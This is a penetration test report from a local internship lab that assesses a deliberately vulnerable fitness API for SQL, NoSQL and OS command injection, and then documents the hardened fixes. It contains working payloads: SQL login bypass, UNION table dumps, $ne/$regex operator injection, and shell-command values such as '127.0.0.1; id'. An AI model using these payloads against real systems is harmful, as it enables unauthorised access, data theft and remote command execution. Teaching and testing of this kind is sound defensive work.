# API Penetration Test Report — Injection Attacks

**Project:** Fitness API Security Assessment & Hardening Framework
**Week:** 6 of 12 — Injection Attacks (SQLi, NoSQLi, Command Injection)
**Target:** FitTrack lab API (`app/app.py`), `http://127.0.0.1:5000`
**Scope:** Local lab instance only. All testing performed against a
self-hosted target on loopback. No third-party or production systems
were touched.
**Classification:** Intermediate — authorised internship lab exercise.

---

## 1. Executive Summary

The FitTrack API was assessed for the three major injection classes called
out in the OWASP API Security Top 10 and the OWASP Testing Guide: **SQL
Injection**, **NoSQL Injection**, and **OS Command Injection**. The
vulnerable build (`/api/v1/*`) was found to be exploitable in all three
categories, allowing an unauthenticated attacker to:

- bypass authentication and log in as any user,
- extract the full user table (usernames, plaintext passwords, emails) and
  database schema,
- bypass a PIN-protected profile and dump every profile document including
  API keys,
- recover a secret PIN character-by-character with no direct output (blind),
- execute arbitrary operating-system commands as `root`.

A hardened build (`/api/v2/*`) was implemented alongside each flaw and
re-tested with the same payloads; **every attack was blocked**. The report
below documents each finding with the exact payloads sent and the observed
responses, followed by the remediation applied.

### Findings at a glance

| # | Finding | Class | Severity (CVSS-style) | v1 | v2 |
|---|---------|-------|-----------------------|----|----|
| F-01 | Authentication bypass via SQLi | SQLi | **Critical (9.8)** | Vulnerable | Fixed |
| F-02 | UNION-based data & schema extraction | SQLi | **Critical (9.1)** | Vulnerable | Fixed |
| F-03 | Error-based information disclosure | SQLi | High (7.5) | Vulnerable | Fixed |
| F-04 | Boolean-blind injection (numeric) | SQLi | High (7.1) | Vulnerable | Fixed |
| F-05 | NoSQL operator injection (auth bypass) | NoSQLi | **Critical (9.1)** | Vulnerable | Fixed |
| F-06 | NoSQL mass document disclosure | NoSQLi | High (7.5) | Vulnerable | Fixed |
| F-07 | Blind NoSQL extraction via `$regex` | NoSQLi | High (7.4) | Vulnerable | Fixed |
| F-08 | OS command injection (ping) | CMDi | **Critical (9.9)** | Vulnerable | Fixed |
| F-09 | OS command injection (export filename) | CMDi | **Critical (9.9)** | Vulnerable | Fixed |
| F-10 | Excessive data exposure (API3:2019) | Design | Medium (5.3) | Vulnerable | Fixed |

---

## 2. Methodology

Testing followed the OWASP Web Security Testing Guide injection methodology:

1. **Map** endpoints that accept user-controlled input (login, search,
   lookup-by-id, profile login/search, device ping, export).
2. **Probe** each parameter with a single meta-character (`'`, `;`, `{"$ne"}`)
   and watch for error messages or behavioural change.
3. **Confirm** with a benign true/false pair (`1=1` vs `1=2`,
   `ping 127.0.0.1` vs `; id`).
4. **Exploit** to demonstrate impact (dump data, bypass auth, run commands).
5. **Extract blind** where no output is returned (boolean / timing / regex).
6. **Re-test** the hardened endpoint with the identical payloads.

The same workflow maps directly onto **Burp Suite Repeater** (single
payload, observe response) and **Burp Suite Intruder** (payload lists in
`scripts/payloads/`, Sniper/Cluster-bomb attack types). The Python scripts in
`scripts/` automate the same requests so the assessment is repeatable.

---

## 3. Detailed Findings

### F-01 — Authentication bypass via SQL Injection — *Critical*

**Endpoint:** `POST /api/v1/login`
**Root cause:** The username/password are concatenated straight into the SQL
string:

```python
query = (f"SELECT id, username, role FROM users "
         f"WHERE username = '{username}' AND password = '{password}'")
```

**Payload**

```json
{ "username": "admin'--", "password": "anything" }
```

The `--` comments out the password check, so the query becomes
`... WHERE username = 'admin'--' AND password = '...'`.

**Observed response** (`200 OK`)

```json
{
  "message": "login successful",
  "user": {"id": 1, "role": "admin", "username": "admin"},
  "token": "fake-jwt-for-admin"
}
```

Logged in as `admin` with no valid password. Payload `' OR 1=1--` also
succeeds (returns the first row).

**Impact:** Complete authentication bypass; full account takeover.

---

### F-02 — UNION-based data & schema extraction — *Critical*

**Endpoint:** `GET /api/v1/workouts/search?activity=...`
**Payload (data)**

```
running' UNION SELECT id,username,password,email FROM users--
```

**Observed response (excerpt)** — the user table was dumped through the
workout columns:

```json
{"results": [
  {"id": 1, "activity": "admin", "duration_min": "Adm1n!FitTrack", "calories": "admin@fittrack.local"},
  {"id": 2, "activity": "alice", "duration_min": "alicepass123",   "calories": "alice@fittrack.local"}
]}
```

**Payload (schema)**

```
nope' UNION SELECT 1,name,sql,4 FROM sqlite_master--
```

Returned the table/index names (`users`, `workouts`, `sqlite_autoindex_users_1`)
and their `CREATE` statements, revealing the full schema.

**Impact:** Disclosure of all usernames, **plaintext passwords**, emails,
and the complete database schema.

---

### F-03 — Error-based information disclosure — *High*

**Endpoint:** `GET /api/v1/workouts/search?activity=running'`
A single trailing quote triggers a verbose DB error returned to the client:

```json
{"error": "unrecognized token: \"'running''\"", "query": "SELECT id, activity, ... WHERE activity = 'running''"}
```

**Impact:** The error leaks the live SQL query and confirms injectability —
a textbook oracle for an attacker and the basis of error-based extraction.

---

### F-04 — Boolean-blind injection (numeric context) — *High*

**Endpoint:** `GET /api/v1/workouts/<id>` (id is interpolated, not bound)
**Payloads / responses**

| Payload | Result |
|---------|--------|
| `1 AND 1=1` | `200` — row returned (condition true) |
| `1 AND 1=2` | `404` — no row (condition false) |
| `1 OR 1=1`  | `200` — row returned |

The response flips between `200` and `404` with the truth of the injected
condition, giving a blind boolean oracle usable to extract data one bit at
a time (e.g.
`1 AND (SELECT substr(password,1,1) FROM users WHERE username='admin')='A'`).

---

### F-05 — NoSQL operator injection → auth bypass — *Critical*

**Endpoint:** `POST /api/v1/profile/login`
The raw JSON values are passed as the query filter, so a JSON **object**
becomes a Mongo-style operator instead of a string comparison.

**Payload**

```json
{ "username": "admin", "pin": { "$ne": "" } }
```

`pin == "" is false` → `$ne` matches any PIN → login succeeds.

**Observed response** (`200 OK`)

```json
{"message": "profile unlocked",
 "profile": {"username": "admin", "pin": "9931", "plan": "enterprise",
             "api_key": "FT-ADMIN-7f3c9e", "weight_kg": 82}}
```

`{"username": {"$ne": ""}, "pin": {"$ne": ""}}` logs in without even
knowing a username.

**Impact:** PIN bypass and disclosure of the admin API key.

---

### F-06 — NoSQL mass document disclosure — *High*

**Endpoint:** `POST /api/v1/profile/search`
**Payload**

```json
{ "filter": { "username": { "$ne": "" } } }
```

**Observed:** all 4 profile documents returned, each including `pin` and
`api_key`. The entire profile collection is dumped with one always-true
operator.

---

### F-07 — Blind NoSQL extraction via `$regex` — *High*

**Endpoint:** `POST /api/v1/profile/login`
Where the PIN is not echoed, `$regex` turns the login into a blind oracle.
Scripted digit-by-digit anchoring (`^9`, `^99`, …) recovered the admin PIN:

```
admin PIN starts with '9'  -> 200 unlocked
admin PIN starts with '99' -> 200 unlocked
...
[+] Recovered admin PIN via blind regex: '9931'
```

**Impact:** Full secret recovery with zero direct output.

---

### F-08 — OS command injection (device ping) — *Critical*

**Endpoint:** `POST /api/v1/devices/ping`
**Root cause:** `subprocess.run(f"ping -c 1 -W 1 {host}", shell=True)`

**Payload**

```json
{ "host": "127.0.0.1; id" }
```

**Observed response**

```json
{"command": "ping -c 1 -W 1 127.0.0.1; id",
 "stdout": "uid=0(root) gid=0(root) groups=0(root)\n", "rc": 0}
```

Arbitrary commands run **as root**. Confirmed blind/time-based too:
`127.0.0.1; sleep 3` delayed the response to **3.006 s**, proving execution
even without visible output.

**Impact:** Remote code execution as root → full host compromise.

---

### F-09 — OS command injection (export filename) — *Critical*

**Endpoint:** `POST /api/v1/export`
**Payload**

```json
{ "filename": "x.csv; id #" }
```

**Observed response**

```json
{"stdout": "uid=0(root) gid=0(root) groups=0(root)\n", "stderr": ""}
```

A second RCE sink via an interpolated filename. `x.csv && ls /tmp #`
listed the server's temp directory.

---

### F-10 — Excessive data exposure (OWASP API3:2019) — *Medium*

Even without injection, the v1 profile endpoints return `pin` and `api_key`
in full to any caller. Sensitive fields should never leave the server.
This compounds every finding above. Fixed in v2 by returning only
`username` and `plan`.

---

## 4. Remediation (implemented in `/api/v2/*`)

| Finding | Fix applied |
|---------|-------------|
| F-01–F-04 (SQLi) | **Parameterised queries** (`?` placeholders); input **allow-lists** for activity; type-enforced route converter `<int:id>`; username regex validation. |
| F-05–F-07 (NoSQLi) | **Type checking** — reject any value that is not a plain `str`, which neutralises `{"$ne": ...}`; explicit `{"$eq": ...}` filters; format validation (`^[0-9]{4}$` for PIN). |
| F-08–F-09 (CMDi) | **No shell** — `subprocess.run([...], shell=False)` with an argument list; `host` must parse as a real IP (`ipaddress.ip_address`); export uses pure-Python file I/O with a strict filename regex. |
| F-10 (data exposure) | Response whitelisting — only non-sensitive fields serialised. |
| General | Generic 500 handler; `VERBOSE_ERRORS` disabled in the hardened path so DB errors are not leaked. |

### Verification

Re-running `scripts/run_all.py` against the identical payloads shows every
v2 endpoint returning `400 Bad Request` (or a safely scoped `200`) with no
injection, no data leak, and no command execution. Raw evidence is saved in
`evidence/*.json`.

---

## 5. Secure-coding principles applied

1. **Never build a query (SQL or NoSQL) or a shell command from
   user input by string concatenation.** Use parameterisation / argument
   lists.
2. **Validate on an allow-list**, not a deny-list — define what *good*
   looks like (an integer, a known activity, a 4-digit PIN, an IP address).
3. **Enforce types** — a JSON field that should be a string must be
   rejected if it arrives as an object; this single check kills NoSQL
   operator injection.
4. **Avoid the shell entirely** when invoking external programs.
5. **Fail closed and fail quiet** — generic errors to the client, detail
   to server logs.
6. **Minimise data exposure** (API3:2019) — return only the fields the
   caller needs.

## 6. References

- OWASP SQL Injection Prevention Cheat Sheet —
  https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- OWASP API Security Top 10 — API3:2019 Excessive Data Exposure
- OWASP Testing Guide — Testing for NoSQL / Command Injection
- OWASP Injection Prevention Cheat Sheet
